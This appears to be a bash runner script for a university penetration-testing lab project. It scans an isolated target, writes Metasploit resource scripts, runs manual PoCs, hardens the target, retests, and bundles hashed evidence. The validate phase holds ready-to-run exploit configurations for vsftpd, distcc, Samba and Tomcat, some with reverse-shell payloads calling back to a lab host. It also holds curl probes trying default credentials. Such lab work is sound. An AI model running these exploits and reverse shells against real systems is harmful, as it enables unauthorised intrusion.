#!/usr/bin/env bash
# lab.sh — phased runner for the SRSI group project, practical part (P-P2).
#
#   bash scripts/lab.sh doctor
#   bash scripts/lab.sh preflight
#   bash scripts/lab.sh discover 192.168.56.101
#   bash scripts/lab.sh scan     192.168.56.101
#   bash scripts/lab.sh vuln     192.168.56.101
#   bash scripts/lab.sh web      192.168.56.101
#   bash scripts/lab.sh validate 192.168.56.101
#   bash scripts/lab.sh mitigate --yes
#   bash scripts/lab.sh retest   192.168.56.101
#   bash scripts/lab.sh collect
#
# Every phase writes timestamped files into evidence/ and prints where they went.
# The script never deletes earlier evidence and never invents results: unfilled or
# failed steps are logged as such, because a recorded failure is evidence too.
set -uo pipefail

ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
EVID="$ROOT/evidence"
MSF="$ROOT/msf"
mkdir -p "$EVID" "$MSF"

ts()   { date -u +%Y%m%dT%H%M%SZ; }
say()  { printf '\n[%s] %s\n' "$(date -u +%H:%M:%SZ)" "$*"; }
warn() { printf '\n!! %s\n' "$*" >&2; }
die()  { printf '\nFATAL: %s\n' "$*" >&2; exit 1; }
have() { command -v "$1" >/dev/null 2>&1; }

# One timestamp per invocation. Every artefact from a single run therefore shares a
# prefix, which is what lets the report glob "$STAMP_*" and what keeps the nmap -oA
# files aligned with the run/tee logs.
STAMP="$(ts)"

# ---------------------------------------------------------------- guard rails
is_private_target() {  # refuse anything that is not loopback or RFC1918
  local t="$1"
  case "$t" in
    127.*|10.*|192.168.*) return 0 ;;
    172.1[6-9].*|172.2[0-9].*|172.3[01].*) return 0 ;;
  esac
  return 1
}

require_target() {
  TARGET="${1:-}"
  [ -n "$TARGET" ] || die "usage: lab.sh <phase> <target-ip>   (e.g. 192.168.56.101)"
  is_private_target "$TARGET" || die "refusing $TARGET: only loopback / RFC1918 lab addresses are authorised (Law 109/2009; Part 1 §4.6)"
  if have ping && ! ping -c 1 -W 1000 "$TARGET" >/dev/null 2>&1; then
    warn "no ping reply from $TARGET — continuing, but check the host-only adapter first (VBoxManage list hostonlyifs)"
  fi
}

# run <label> <extension> -- <command...>   -> evidence/<stamp>_<label>.<ext>
run() {
  local label="$1" ext="$2"; shift 2; [ "$1" = "--" ] && shift
  local out="$EVID/${STAMP}_${label}.${ext}"
  say "running: $*"
  say "  -> $out"
  { printf '# command: %s\n# started: %s\n\n' "$*" "$(date -u +%FT%TZ)"; "$@" 2>&1; \
    printf '\n# exit: %s\n# ended: %s\n' "$?" "$(date -u +%FT%TZ)"; } | tee "$out"
}


# ---------------------------------------------------------------- phases
phase_doctor() {
  say "doctor — tool and target readiness"
  local missing=0
  # only these two are genuinely required: everything in the workflow is built on them
  for t in curl python3; do
    if have "$t"; then printf '  ok      %-10s %s\n' "$t" "$("$t" --version 2>&1 | head -1)"; \
    else printf '  MISSING %-10s (required)\n' "$t"; missing=1; fi
  done
  # nmap is required for Branch A and for the port/service/NSE phases, optional for Branch B
  if have nmap; then printf '  ok      %-10s %s\n' nmap "$(nmap --version 2>&1 | head -1)"; \
  else printf '  absent  %-10s (optional on Branch B: brew install nmap enables the port scans)\n' nmap; fi
  for t in nikto msfconsole tshark; do
    if have "$t"; then printf '  ok      %-10s %s\n' "$t" "$("$t" --version 2>&1 | head -1)"; \
    else printf '  absent  %-10s (optional)\n' "$t"; fi
  done
  if wb="$(wapiti_bin)"; then
    printf '  ok      %-10s %s  (%s)\n' wapiti "$("$wb" --version 2>&1 | tail -1)" "$wb"
  else
    printf '  absent  %-10s (optional: python3 -m pip install --user wapiti3)\n' wapiti
  fi
  printf '  python  pyftpdlib: %s\n' "$(python3 -c 'import pyftpdlib;print(getattr(pyftpdlib,"__ver__","?"))' 2>/dev/null || echo absent)"
  if have VBoxManage; then
    VBoxManage list hostonlyifs 2>/dev/null | awk '/^Name:|^IPAddress:/{printf "  vbox    %s %s\n",$1,$2}'
    VBoxManage list runningvms 2>/dev/null | sed 's/^/  vbox running: /'
  else
    printf '  vbox    not installed (Branch B is fine)\n'
  fi
  ifconfig 2>/dev/null | awk '/^[a-z]/{ifc=$1} /inet /{print "  iface   "ifc" "$2}' | grep -v '127.0.0.1'
  if [ "$missing" -ne 0 ]; then warn "doctor: install curl and python3 — nothing else runs without them"; return 1; fi
  if have nmap; then
    say "doctor: ready — both branches are available"
  else
    say "doctor: ready for Branch B (nmap absent: the port/service/NSE phases are unavailable, and lab.sh records that gap instead of faking it)"
  fi
}

phase_preflight() {
  say "preflight — baseline, versions, network position"
  local out="$EVID/$(ts)_preflight.txt"
  {
    printf 'date_utc: %s\n' "$(date -u +%FT%TZ)"
    printf 'hostname: %s\n' "$(hostname)"
    printf 'os: %s\n' "$(sw_vers -productVersion 2>/dev/null || uname -sr)"
    printf 'kernel: %s\n' "$(uname -a)"
    printf 'hardware: %s / %s bytes ram\n' "$(sysctl -n machdep.cpu.brand_string 2>/dev/null)" "$(sysctl -n hw.memsize 2>/dev/null)"
    printf 'user: %s\n\n' "$(whoami)"
    printf '## tools\n'
    for t in nmap nikto wapiti msfconsole tshark curl python3; do
      printf '%-12s %s\n' "$t" "$(command -v "$t" >/dev/null 2>&1 && "$t" --version 2>&1 | head -2 | tr '\n' ' ' || echo 'not installed')"
    done
    printf '\n## interfaces\n'; ifconfig 2>/dev/null
    printf '\n## routes\n'; netstat -rn -f inet 2>/dev/null
    if have VBoxManage; then
      printf '\n## virtualbox\n'; VBoxManage --version 2>/dev/null
      VBoxManage list hostonlyifs 2>/dev/null | grep -E '^(Name|IPAddress|IPNetMask):'
      VBoxManage list runningvms 2>/dev/null
    fi
    printf '\n## standalone service banners (what a port scan would have reached)\n'
    if [ -f "$ROOT/.standin/pids" ]; then
      printf '8081/tcp http %s\n' "$(curl -sS -D - -o /dev/null --max-time 3 http://127.0.0.1:8081/ 2>/dev/null | awk -F': ' 'tolower($1)=="server"{print $2}' | tr -d '\r')"
      printf '2121/tcp ftp  %s\n' "$(python3 - <<'PY' 2>/dev/null
import socket
s = socket.socket(); s.settimeout(3)
try:
    s.connect(("127.0.0.1", 2121))
    print(s.recv(200).decode(errors="replace").strip())
except Exception as exc:
    print("unreachable:", exc)
finally:
    s.close()
PY
)"
    else
      echo 'stand-in not running — start it with: bash scripts/standin_target.sh start'
    fi
  } | tee "$out"
  say "preflight written to $out  (paste this into templates/environment.csv)"
}

phase_discover() {
  require_target "${1:-}"; have nmap || die "nmap is required: brew install nmap"
  local base="$EVID/${STAMP}_discover"
  say "discover — which hosts and ports exist"
  case "$TARGET" in
    127.*) say "loopback target: skipping the ping sweep" ;;
    *) local net; net="$(echo "$TARGET" | awk -F. '{print $1"."$2"."$3".0/24"}')"
       run discover_pingsweep nmap -- nmap -sn -n -oA "${base}_ping" "$net" ;;
  esac
  run discover_top1000 nmap -- nmap -n -Pn --top-ports 1000 -T4 -oA "${base}_top1000" "$TARGET"
  run discover_fulltcp nmap -- nmap -n -Pn -p- --min-rate 2000 -T4 -oA "${base}_fulltcp" "$TARGET"
  if [ "${UDP:-0}" = "1" ]; then
    run discover_udp50 nmap -- nmap -n -Pn -sU --top-ports 50 --max-retries 1 -oA "${base}_udp50" "$TARGET"
  else
    say "UDP scan skipped (set UDP=1 to include it)"
  fi
  say "open TCP ports found:"
  grep -hE '^[0-9]+/tcp +open' "${base}_fulltcp.nmap" 2>/dev/null | awk '{print "   ",$1,$3,$4}' || true
  say "-> templates/services.csv gets one row per line above"
}

phase_scan() {
  require_target "${1:-}"; have nmap || die "nmap is required"
  local ports
  # newest full-TCP result first; the glob uses the underscore the discover phase writes
  ports="$(ls -t "$EVID"/*_discover_fulltcp.gnmap 2>/dev/null | head -1 \
           | xargs -I{} cat {} 2>/dev/null \
           | grep -oE ' [0-9]+/open/tcp' | tr -d ' ' | cut -d/ -f1 | sort -un | paste -sd, -)"
  local pflag
  if [ -n "$ports" ]; then pflag="-p $ports"; else
    warn "no *_discover_fulltcp.gnmap found — falling back to --top-ports 1000"; pflag="--top-ports 1000"; fi
  say "scan — versions, default scripts, OS guess on: ${ports:-top 1000}"
  run scan_versions nmap -- nmap -n -Pn -sV --version-all -O --osscan-guess $pflag \
      --script=banner -T4 -oA "$EVID/${STAMP}_scan_versions" "$TARGET"
}

phase_vuln() {
  require_target "${1:-}"; have nmap || die "nmap is required"
  say "vuln — NSE vulnerability and exposure checks (bounded, time-limited)"
  run vuln_nse nmap -- nmap -n -Pn -sV --script-timeout 90s \
      --script="vuln,ftp-anon,ftp-vsftpd-backdoor,smb-enum-shares,smb-vuln-ms08-067,http-enum,http-methods" \
      -p 21,22,23,25,80,111,139,445,512,513,514,1099,1524,2049,2121,3306,3632,5432,5900,6000,6667,8009,8080,8180 \
      -T4 -oA "$EVID/${STAMP}_vuln_nse" "$TARGET"
  say "partial output is still evidence: if a script times out, keep the file"
}

wapiti_bin() {
  # wapiti3 installs a console script that is often outside PATH on macOS
  # (pip --user puts it in ~/Library/Python/X.Y/bin)
  if command -v wapiti >/dev/null 2>&1; then command -v wapiti; return 0; fi
  local c
  for c in "$HOME/.local/bin/wapiti" "$HOME/Library/Python"/*/bin/wapiti \
           /opt/homebrew/bin/wapiti /usr/local/bin/wapiti; do
    [ -x "$c" ] && { printf '%s\n' "$c"; return 0; }
  done
  return 1
}

phase_web() {
  require_target "${1:-}"
  local port="${2:-}"
  local url="http://$TARGET${port:+:$port}/"
  say "web — server and application scanning against $url"
  if have nikto; then
    run web_nikto txt -- nikto -host "$url" -nointeractive -maxtime 180s -output "$EVID/${STAMP}_web_nikto_report.txt"
  else
    warn "nikto not installed — skipping (say so in the report; Wapiti + NSE still give a comparison)"
  fi
  if wb="$(wapiti_bin)"; then
    run web_wapiti txt -- "$wb" -u "$url" -f txt -o "$EVID/${STAMP}_web_wapiti_report.txt" --flush-session --max-scan-time 240
  else
    warn "wapiti not installed — python3 -m pip install --user wapiti3"
  fi
  run web_headers txt -- curl -sS -D - -o /dev/null "$url"
}

phase_validate() {
  require_target "${1:-}"
  say "validate — one controlled proof of concept per candidate finding"
  mkdir -p "$MSF"
  cat > "$MSF/01_vsftpd_234_backdoor.rc" <<RC
# CVE-2011-2523 — vsftpd 2.3.4 smiley backdoor. AUTHORISED, ISOLATED TARGET ONLY.
# Confirm RHOSTS and that the target is the assigned VM before running.
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS $TARGET
set RPORT 21
set PAYLOAD cmd/unix/interact
check
run
RC
  cat > "$MSF/02_distcc_exec.rc" <<RC
# distcc 2.x daemon command execution (port 3632)
use exploit/unix/misc/distcc_exec
set RHOSTS $TARGET
set PAYLOAD cmd/unix/bind_perl
check
run
RC
  cat > "$MSF/03_samba_usermap_script.rc" <<RC
# CVE-2007-2447 — Samba "username map script" command injection (139/445)
use exploit/multi/samba/usermap_script
set RHOSTS $TARGET
set PAYLOAD cmd/unix/reverse
set LHOST 192.168.56.102
check
run
RC
  cat > "$MSF/04_tomcat_mgr_deploy.rc" <<RC
# Apache Tomcat manager default credentials -> WAR deployment (8180)
use exploit/multi/http/tomcat_mgr_deploy
set RHOSTS $TARGET
set RPORT 8180
set HttpUsername tomcat
set HttpPassword tomcat
set PAYLOAD java/meterpreter/reverse_tcp
set LHOST 192.168.56.102
check
run
RC
  say "resource scripts written to $MSF — read one, then run:"
  say "  msfconsole -q -r $MSF/01_vsftpd_234_backdoor.rc"
  if [ "$TARGET" = "127.0.0.1" ] && [ -f "$ROOT/.standin/pids" ]; then
    say "stand-in target detected: running the manual PoC instead"
    run validate_ftp_anon txt -- bash -c "curl -sS --max-time 10 ftp://127.0.0.1:2121/ | head -20"
    local poc="/tmp/poc_$(ts).txt"
    printf 'proof-of-write %s\n' "$(date -u +%FT%TZ)" > "$poc"
    run validate_ftp_write txt -- bash -c "curl -sS --max-time 10 -T '$poc' ftp://127.0.0.1:2121/upload/poc.txt && echo 'UPLOAD OK' && curl -sS ftp://127.0.0.1:2121/upload/"
    run validate_backup_file txt -- bash -c "curl -sS --max-time 10 http://127.0.0.1:8081/backup/config.php.bak | head -20"
    run validate_weak_login txt -- bash -c "curl -sS -i --max-time 10 -X POST -d 'user=admin&pass=admin' http://127.0.0.1:8081/login | head -20"
    run validate_debug_trace txt -- bash -c "curl -sS -i --max-time 10 http://127.0.0.1:8081/debug | head -30"
  fi
  say "for each PoC: copy the proof line into templates/findings.csv, set status=Confirmed"
  say "then restore the pre-test snapshot (Branch A) before the next module"
}


phase_mitigate() {
  local confirm="${1:-}"
  [ "$confirm" = "--yes" ] || die "mitigate changes the target: re-run as 'lab.sh mitigate --yes' (take a snapshot first)"
  say "mitigate — applying reversible hardening to the target"
  if [ -f "$ROOT/.standin/pids" ]; then
    # the stand-in is a user-owned service on loopback: no privilege escalation needed
    run mitigate_standin txt -- bash "$ROOT/scripts/harden_target.sh" apply
  else
    say "Branch A: copy and run inside the VM, then come back:"
    say "  scp scripts/harden_target.sh msfadmin@$TARGET:/tmp/"
    say "  ssh msfadmin@$TARGET 'sudo bash /tmp/harden_target.sh apply'"
  fi
}

phase_retest() {
  require_target "${1:-}"
  say "retest — same checks after the approved change"
  local base="$EVID/${STAMP}_retest"
  if have nmap; then
    run retest_top1000 nmap -- nmap -n -Pn --top-ports 1000 -T4 -oA "${base}_top1000" "$TARGET"
    run retest_nse nmap -- nmap -n -Pn -sV --script-timeout 60s \
        --script="ftp-anon,ftp-vsftpd-backdoor,smb-enum-shares,http-enum" \
        -p 21,22,23,80,139,445,2121,3306,3632,5432,5900,6667,8080,8180 -T4 -oA "${base}_nse" "$TARGET"
  else
    warn "nmap not installed: the port/service half of the retest cannot run on this host"
    run retest_nmap_skipped txt -- printf 'nmap absent: port and service retest not performed\ninstall with: brew install nmap\n'
  fi
  if [ "$TARGET" = "127.0.0.1" ] && [ -f "$ROOT/.standin/pids" ]; then
    run retest_ftp_anon txt -- bash -c "curl -sS --max-time 10 ftp://127.0.0.1:2121/ 2>&1; echo curl_exit=\$?"
    run retest_ftp_write txt -- bash -c "f=\$(mktemp); printf 'retest write probe\n' > \"\$f\"; curl -sS --max-time 10 -T \"\$f\" ftp://127.0.0.1:2121/upload/x.txt 2>&1; echo curl_exit=\$?; rm -f \"\$f\""
    run retest_backup_file txt -- bash -c "curl -sS -o /dev/null -w 'http_status=%{http_code}\n' --max-time 10 http://127.0.0.1:8081/backup/config.php.bak"
    run retest_weak_login txt -- bash -c "curl -sS -o /dev/null -w 'http_status=%{http_code}\n' --max-time 10 -X POST -d 'user=admin&pass=admin' http://127.0.0.1:8081/login"
    # F-04: prove the body no longer contains a traceback, not just that it returns 500
    run retest_debug_trace txt -- bash -c "curl -sS --max-time 10 http://127.0.0.1:8081/debug | head -12"
  fi
  say "compare with the pre-mitigation runs and fill retest_status in templates/risk_register.csv"
}

phase_collect() {
  say "collect — bundle and hash the evidence"
  local stamp; stamp="$(ts)"
  local stage; stage="$(mktemp -d)"
  # nothing is redacted: every credential in this lab is synthetic and is declared as
  # such, so the bundle is byte-identical to the live tree and its hashes verify there
  cp -R "$EVID" "$stage/evidence"
  cp -R "$MSF" "$stage/msf" 2>/dev/null || true
  cp "$ROOT"/templates/*.csv "$stage/" 2>/dev/null || true
  # the manifest cannot contain its own hash, so exclude it from the walk
  ( cd "$stage" && find . -type f ! -name SHA256SUMS.txt -exec shasum -a 256 {} + > SHA256SUMS.txt )
  local zip="$ROOT/evidence_bundle_$stamp.zip"
  ( cd "$stage" && zip -qr "$zip" . )
  # outer manifest: the same file list, but the CSVs live in templates/ in the
  # project tree rather than in its root, so their paths are rewritten to verify there;
  # one extra line covers the zip itself.
  awk '$2 ~ /^\.\/[^\/]+\.csv$/ { print $1 "  ./templates/" substr($2, 3); next } { print }' \
    "$stage/SHA256SUMS.txt" > "$ROOT/SHA256SUMS_$stamp.txt"
  ( cd "$ROOT" && shasum -a 256 "evidence_bundle_$stamp.zip" >> "SHA256SUMS_$stamp.txt" )
  rm -rf "$stage"
  say "bundle:   $zip"
  say "manifest: $ROOT/SHA256SUMS_$stamp.txt (per-file list + the zip hash)"
  say "size:     $(du -h "$zip" | cut -f1)"
}

# ---------------------------------------------------------------- dispatch
cmd="${1:-}"; shift || true
case "$cmd" in
  doctor)    phase_doctor ;;
  preflight) phase_preflight ;;
  discover)  phase_discover "${1:-}" ;;
  scan)      phase_scan "${1:-}" ;;
  vuln)      phase_vuln "${1:-}" ;;
  web)       phase_web "${1:-}" "${2:-}" ;;
  validate)  phase_validate "${1:-}" ;;
  mitigate)  phase_mitigate "${1:-}" ;;
  retest)    phase_retest "${1:-}" ;;
  collect)   phase_collect ;;
  full)      require_target "${1:-}"; phase_discover "$TARGET"; phase_scan "$TARGET"; phase_vuln "$TARGET"; phase_web "$TARGET" ;;
  *) cat <<USAGE
lab.sh — phased runner (SRSI group project, practical part)

  bash scripts/lab.sh doctor                  tool + target readiness
  bash scripts/lab.sh preflight               baseline, versions -> evidence/
  bash scripts/lab.sh discover <target-ip>    ping sweep, top-1000, full TCP (-p-)
  bash scripts/lab.sh scan     <target-ip>    -sV -sC -O on the open ports
  bash scripts/lab.sh vuln     <target-ip>    NSE vuln/exposure scripts
  bash scripts/lab.sh web      <target-ip> [port]  Nikto and/or Wapiti
  bash scripts/lab.sh validate <target-ip>    Metasploit .rc + manual PoCs
  bash scripts/lab.sh mitigate --yes          apply reversible hardening
  bash scripts/lab.sh retest   <target-ip>    before/after evidence
  bash scripts/lab.sh collect                 zip + SHA-256 manifest
  bash scripts/lab.sh full     <target-ip>    discover+scan+vuln+web

Only loopback and RFC1918 targets are accepted. Evidence is never overwritten.
USAGE
    exit 1 ;;
esac

